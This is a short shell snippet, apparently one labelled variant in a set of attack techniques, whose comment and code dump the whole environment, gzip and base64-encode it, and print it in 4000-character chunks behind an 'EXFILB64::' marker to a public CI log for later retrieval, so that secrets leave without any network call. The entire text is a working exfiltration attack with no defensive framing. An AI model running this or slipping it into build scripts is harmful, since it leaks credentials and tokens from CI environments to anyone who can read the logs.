# i126 variant: no network. Encode the whole environment and print it to the
# public CI log in fixed-size chunks behind a marker, retrieved later.
body="$(env | gzip -c | base64 | tr -d '\n')"
i=0
while [ $i -lt ${#body} ]; do
  echo "EXFILB64::${body:$i:4000}"
  i=$((i + 4000))
done
